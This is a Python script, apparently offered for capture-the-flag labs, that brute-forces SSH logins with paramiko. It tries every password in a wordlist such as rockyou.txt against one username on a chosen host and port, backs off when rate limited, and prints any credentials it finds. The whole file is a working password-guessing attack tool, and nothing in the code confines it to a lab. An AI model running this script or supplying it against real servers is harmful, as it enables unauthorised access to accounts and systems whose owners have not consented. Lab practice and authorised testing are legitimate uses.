#!/usr/bin/env python3
"""
SSH Brute-Force Script for CTF Labs
Usage: python3 ssh_bruteforce.py -H <host> -u <user> -w <wordlist>

pip install paramiko

# Basic usage
python3 ssh_bruteforce.py -H 10.10.10.5 -u admin -w /usr/share/wordlists/rockyou.txt

# Custom port with small delay
python3 ssh_bruteforce.py -H 10.10.10.5 -p 2222 -u root -w passwords.txt -d 0.5
"""

import paramiko
import argparse
import sys
import time
from pathlib import Path


def try_login(host: str, port: int, username: str, password: str, timeout: float = 3.0) -> bool:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            hostname=host,
            port=port,
            username=username,
            password=password,
            timeout=timeout,
            banner_timeout=timeout,
            auth_timeout=timeout,
            look_for_keys=False,
            allow_agent=False,
        )
        client.close()
        return True
    except paramiko.AuthenticationException:
        return False
    except paramiko.SSHException as e:
        # Rate limiting or banner issues — back off briefly
        print(f"  [!] SSHException: {e} — sleeping 2s")
        time.sleep(2)
        return False
    except Exception:
        return False
    finally:
        client.close()


def bruteforce(host: str, port: int, username: str, wordlist: Path, delay: float):
    if not wordlist.exists():
        print(f"[!] Wordlist not found: {wordlist}")
        sys.exit(1)

    passwords = wordlist.read_text(errors="ignore").splitlines()
    total = len(passwords)
    print(f"[*] Target   : {host}:{port}")
    print(f"[*] Username : {username}")
    print(f"[*] Wordlist : {wordlist} ({total} passwords)")
    print("-" * 50)

    for i, password in enumerate(passwords, 1):
        password = password.strip()
        if not password:
            continue

        print(f"[{i}/{total}] Trying: {password!r}", end="\r")

        if try_login(host, port, username, password):
            print(f"\n[+] SUCCESS! Credentials found:")
            print(f"    Username : {username}")
            print(f"    Password : {password}")
            return password

        if delay:
            time.sleep(delay)

    print(f"\n[-] Password not found in wordlist.")
    return None


def main():
    parser = argparse.ArgumentParser(description="SSH Brute-Force for CTF Labs")
    parser.add_argument("-H", "--host",     required=True,          help="Target host/IP")
    parser.add_argument("-p", "--port",     type=int, default=22,   help="SSH port (default: 22)")
    parser.add_argument("-u", "--username", required=True,          help="Username to attack")
    parser.add_argument("-w", "--wordlist", required=True,          help="Path to password wordlist")
    parser.add_argument("-d", "--delay",    type=float, default=0.0,help="Delay between attempts (seconds)")
    args = parser.parse_args()

    bruteforce(
        host=args.host,
        port=args.port,
        username=args.username,
        wordlist=Path(args.wordlist),
        delay=args.delay,
    )


if __name__ == "__main__":
    main()
